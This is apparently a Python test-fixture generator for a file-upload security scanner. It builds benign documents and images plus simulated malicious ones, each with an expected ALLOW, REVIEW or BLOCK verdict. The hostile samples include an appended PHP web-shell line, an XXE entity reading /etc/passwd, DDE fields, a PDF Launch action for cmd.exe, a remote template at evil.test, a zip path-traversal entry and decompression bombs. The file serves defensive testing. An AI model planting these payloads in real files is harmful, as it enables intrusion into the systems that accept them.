"""Creates harmless and simulated-attack files. Nothing here is real malware."""
import io, pathlib, re, struct, sys, zipfile, zlib
from docx import Document
from openpyxl import Workbook
from openpyxl.chart import BarChart, Reference
from PIL import Image
from pypdf import PdfReader, PdfWriter
from reportlab.pdfgen import canvas

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-" + b"STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

def docx():
    d = Document(); d.add_heading("Laporan"); d.add_paragraph("Isi dokumen biasa. " * 50)
    b = io.BytesIO(); Image.effect_noise((200, 200), 50).convert("RGB").save(b, "PNG"); b.seek(0); d.add_picture(b)
    o = io.BytesIO(); d.save(o); return o.getvalue()

def xlsx():
    w = Workbook(); s = w.active
    for i in range(500): s.append([f"baris {i}", i, i * 1.5])
    c = BarChart(); c.add_data(Reference(s, min_col=2, min_row=1, max_row=20)); s.add_chart(c, "E2")
    s["A1"].hyperlink = "https://example.com/"
    o = io.BytesIO(); w.save(o); return o.getvalue()

def pdf(compress=1):
    o = io.BytesIO(); c = canvas.Canvas(o, pageCompression=compress)
    for i in range(5): c.drawString(72, 700, f"Halaman {i}"); c.showPage()
    c.save(); return o.getvalue()

def img(fmt, **k):
    o = io.BytesIO(); Image.effect_noise((640, 480), 80).convert("RGB").save(o, fmt, **k); return o.getvalue()

def rezip(src, add=(), edit=None, raw_dup=False):
    o = io.BytesIO(); zi = zipfile.ZipFile(io.BytesIO(src)); zo = zipfile.ZipFile(o, "w", zipfile.ZIP_DEFLATED)
    for n in zi.namelist():
        b = zi.read(n)
        if edit and n in edit: b = edit[n](b)
        zo.writestr(n, b)
    for n, b in add: zo.writestr(n, b)
    zo.close(); return o.getvalue()

def pdf_w(fn, **enc):
    w = PdfWriter(clone_from=PdfReader(io.BytesIO(pdf()))); fn(w)
    if enc: w.encrypt(**enc)
    o = io.BytesIO(); w.write(o); return o.getvalue()

def pdf_objstm(payload):
    s = zlib.compress(b"9 0 " + payload)
    return b"%%PDF-1.5\n1 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n" % len(s) + s + b"\nendstream\nendobj\nstartxref\n0\n%%EOF\n"

def png_dims(w, h):
    ch = lambda t, b: struct.pack(">I", len(b)) + t + b + struct.pack(">I", zlib.crc32(t + b))
    return b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0)) + ch(b"IDAT", zlib.compress(b"\0" * 100)) + ch(b"IEND", b"")

REL = "word/_rels/document.xml.rels"
def rel(kind, target, mode="External"):
    x = f'<Relationship Id="rX9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{target}" TargetMode="{mode}"/></Relationships>'
    return {REL: lambda b: b.replace(b"</Relationships>", x.encode())}
def field(*runs):
    x = "".join(f'<w:r><w:instrText>{r}</w:instrText></w:r>' for r in runs)
    return {"word/document.xml": lambda b: b.replace(b"</w:body>", f"<w:p>{x}</w:p></w:body>".encode())}

MZ = b"MZ" + b"\0" * 100 + b"This program cannot be run in DOS mode"
D, X = docx(), xlsx()

# name -> (bytes, expected verdict, expected reason code or None)
CASES = {
    "ok.docx": (D, "ALLOW", None), "ok.xlsx": (X, "ALLOW", None), "ok.pdf": (pdf(), "ALLOW", None),
    "ok plain.pdf": (pdf(0), "ALLOW", None), "ok.png": (img("PNG"), "ALLOW", None),
    "ok.jpg": (img("JPEG"), "ALLOW", None), "ok progressive.JPEG": (img("JPEG", progressive=True), "ALLOW", None),
    "camera trailer.jpg": (img("JPEG") + b"\0\0\x01\x0a\x0e\0\0\0Image_UTC_Data1700000000000SEFT", "ALLOW", None),
    "chart in word.docx": (rezip(D, [("word/embeddings/Microsoft_Excel_Sheet1.xlsx", X)]), "ALLOW", None),
    "web link.docx": (rezip(D, edit=rel("hyperlink", "https://www.bni.co.id/")), "ALLOW", None),
    "eicar.pdf": (EICAR, "BLOCK", "TYPE_MISMATCH"),
    "eicar inside.docx": (rezip(D, [("word/media/x.txt", EICAR)]), "BLOCK", "YARA:EICAR_Test_File"),
    "exe renamed.pdf": (MZ, "BLOCK", "TYPE_MISMATCH"), "png named.jpg": (img("PNG"), "BLOCK", "TYPE_MISMATCH"),
    "plain zip.docx": (rezip(b"PK\5\6" + b"\0" * 18, [("a.txt", b"hi")]), "BLOCK", "TYPE_MISMATCH"),
    "empty.pdf": (b"", "BLOCK", "EMPTY_FILE"),
    "report.exe.pdf": (pdf(), "BLOCK", "DOUBLE_EXTENSION"), "gpj\u202Efdp.pdf": (pdf(), "BLOCK", "SUSPICIOUS_NAME"),
    "page.html": (b"<html>", "BLOCK", "TYPE_NOT_ALLOWED"), "noextension": (b"x", "BLOCK", "TYPE_NOT_ALLOWED"),
    "macro.docx": (rezip(D, [("word/vbaProject.bin", b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" + b"\0" * 600)]), "BLOCK", "OFFICE_MACRO"),
    "macro xl4.xlsx": (rezip(X, [("xl/macrosheets/sheet1.xml", b"<a/>")]), "BLOCK", "OFFICE_MACRO"),
    "remote template.docx": (rezip(D, edit=rel("attachedTemplate", "http://evil.test/a.dotm")), "BLOCK", "REMOTE_CONTENT"),
    "remote template escaped.docx": (rezip(D, edit=rel("attachedTemplate", "h&#116;tp://evil.test/a", "&#69;xternal")), "BLOCK", "REMOTE_CONTENT"),
    "remote image.docx": (rezip(D, edit=rel("image", "http://tracker.test/a.png")), "REVIEW", "EXTERNAL_REFERENCE"),
    "script link.docx": (rezip(D, edit=rel("hyperlink", "javascript:alert(1)")), "BLOCK", "DANGEROUS_LINK"),
    "dde split.docx": (rezip(D, edit=field("D", "DEAU", "TO c:\\\\x")), "BLOCK", "OFFICE_DDE"),
    "dde entity.docx": (rezip(D, edit=field("DDE&#65;UTO x")), "BLOCK", "OFFICE_DDE"),
    "xxe.docx": (rezip(D, edit={"word/document.xml": lambda b: b.replace(b"?>", b'?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>', 1)}), "BLOCK", "XML_DOCTYPE"),
    "exe inside.docx": (rezip(D, [("word/media/a.bin", MZ)]), "BLOCK", "EMBEDDED_EXECUTABLE"),
    "zip inside.docx": (rezip(D, [("word/media/a.bin", rezip(b"PK\5\6" + b"\0" * 18, [("a", b"b")]))]), "BLOCK", "EMBEDDED_ARCHIVE"),
    "traversal.docx": (rezip(D, [("../../etc/cron.d/x", b"x")]), "BLOCK", "PATH_TRAVERSAL"),
    "duplicate.docx": (rezip(D, [("word/document.xml", b"<other/>")]), "BLOCK", "ZIP_AMBIGUOUS"),
    "bomb.docx": (rezip(D, [("word/media/b", b"\0" * (300 << 20))]), "BLOCK", "DECOMPRESSION_BOMB"),
    "small bomb.docx": (rezip(D, [("word/media/b", b"\0" * (30 << 20))]), "BLOCK", "DECOMPRESSION_BOMB"),
    "many entries.docx": (rezip(D, [(f"word/m/{i}", b"x") for i in range(6000)]), "BLOCK", "TOO_MANY_ENTRIES"),
    "password.docx": (b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" + b"\0" * 600 + "EncryptedPackage".encode("utf-16le"), "REVIEW", "PASSWORD_PROTECTED"),
    "javascript.pdf": (pdf_w(lambda w: w.add_js("app.alert(1)")), "REVIEW", "PDF_JAVASCRIPT"),
    "javascript escaped.pdf": (pdf_w(lambda w: w.add_js("app.alert(1)")).replace(b"/JavaScript", b"/J#61vaScr#69pt"), "REVIEW", "PDF_JAVASCRIPT"),
    "javascript hidden.pdf": (pdf_objstm(b"<</S/JavaScript/JS(app.alert(1))>>"), "REVIEW", "PDF_JAVASCRIPT"),
    "launch hidden.pdf": (pdf_objstm(b"<</S/Launch/F(cmd.exe)>>"), "BLOCK", "PDF_LAUNCH_ACTION"),
    "attachment.pdf": (pdf_w(lambda w: w.add_attachment("a.txt", b"hi")), "REVIEW", "PDF_EMBEDDED_FILE"),
    "password.pdf": (pdf_w(lambda w: None, user_password="x", algorithm="RC4-128"), "REVIEW", "PASSWORD_PROTECTED"),
    "pdf bomb.pdf": (b"%PDF-1.5\n1 0 obj<</Filter/FlateDecode>>\nstream\n" + zlib.compress(b"\0" * (300 << 20)) + b"\nendstream endobj startxref 0 %%EOF", "BLOCK", "DECOMPRESSION_BOMB"),
    "pdf plus zip.pdf": (pdf() + rezip(b"PK\5\6" + b"\0" * 18, [("a", b"b")]), "BLOCK", "HIDDEN_FILE_APPENDED"),
    "jpg plus zip.jpg": (img("JPEG") + rezip(b"PK\5\6" + b"\0" * 18, [("a", b"b")]), "BLOCK", "HIDDEN_FILE_APPENDED"),
    "webshell.png": (img("PNG") + b"<?php system($_GET['c']); ?>", "BLOCK", "YARA:PHP_Webshell_Code"),
    "huge pixels.png": (png_dims(60000, 60000), "BLOCK", "IMAGE_TOO_LARGE"),
    "truncated.png": (img("PNG")[:5000], "BLOCK", "MALFORMED_IMAGE"), "truncated.jpg": (img("JPEG")[:5000], "BLOCK", "MALFORMED_IMAGE"),
}
